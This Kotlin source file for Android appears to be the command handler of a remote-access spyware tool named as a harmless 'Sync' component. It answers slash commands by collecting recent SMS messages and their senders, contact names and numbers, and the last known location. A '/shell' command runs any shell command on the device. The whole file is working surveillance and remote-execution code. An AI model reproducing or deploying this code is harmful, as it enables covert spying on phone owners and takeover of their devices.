package com.sync

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.location.LocationManager
import android.net.Uri
import android.provider.ContactsContract
import androidx.core.content.ContextCompat

class Tasks(private val ctx: Context) {

    fun run(cmd: String): String {
        val p = cmd.split(" ", limit = 4)
        return try {
            when (p.getOrNull(0)?.lowercase()) {
                "/start" -> "Sync online"
                "/sms" -> sms()
                "/contacts" -> contacts()
                "/loc" -> loc()
                "/shell" -> if (p.size >= 2) shell(cmd.removePrefix("/shell ")) else "usage: /shell cmd"
                else -> "unknown: $cmd"
            }
        } catch (e: Exception) {
            "err: ${e.javaClass.simpleName}: ${e.message}"
        }
    }

    private fun has(perm: String): Boolean =
        ContextCompat.checkSelfPermission(ctx, perm) == PackageManager.PERMISSION_GRANTED

    private fun sms(): String {
        if (!has(Manifest.permission.READ_SMS)) return "permission denied: READ_SMS"
        val sb = StringBuilder()
        val c = ctx.contentResolver.query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC")
            ?: return "no sms cursor"
        try {
            val ia = c.getColumnIndex("address")
            val ib = c.getColumnIndex("body")
            var i = 0
            while (c.moveToNext() && i < 15) {
                val addr = if (ia >= 0) c.getString(ia) else "?"
                val body = if (ib >= 0) c.getString(ib) else "?"
                sb.append("[$addr] ${(body ?: "").take(120)}\n")
                i++
            }
        } finally {
            c.close()
        }
        return sb.toString().ifEmpty { "empty" }
    }

    private fun contacts(): String {
        if (!has(Manifest.permission.READ_CONTACTS)) return "permission denied: READ_CONTACTS"
        val sb = StringBuilder()
        val c = ctx.contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null
        ) ?: return "no contacts cursor"
        try {
            val iname = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
            val inum = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
            var i = 0
            while (c.moveToNext() && i < 30) {
                val name = if (iname >= 0) c.getString(iname) else "?"
                val num = if (inum >= 0) c.getString(inum) else "?"
                sb.append("$name: $num\n")
                i++
            }
        } finally {
            c.close()
        }
        return sb.toString().ifEmpty { "empty" }
    }

    private fun loc(): String {
        if (!has(Manifest.permission.ACCESS_FINE_LOCATION) && !has(Manifest.permission.ACCESS_COARSE_LOCATION))
            return "permission denied: LOCATION"
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        for (p in lm.getProviders(true)) {
            val l = try { lm.getLastKnownLocation(p) } catch (_: Exception) { null } ?: continue
            return "lat=${l.latitude} lon=${l.longitude} acc=${l.accuracy} prov=$p"
        }
        return "no location"
    }

    private fun shell(cmd: String): String {
        return try {
            val p = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val out = p.inputStream.bufferedReader().readText()
            p.waitFor()
            out.ifEmpty { "(no output)" }.take(3500)
        } catch (e: Exception) { "err: ${e.message}" }
    }
}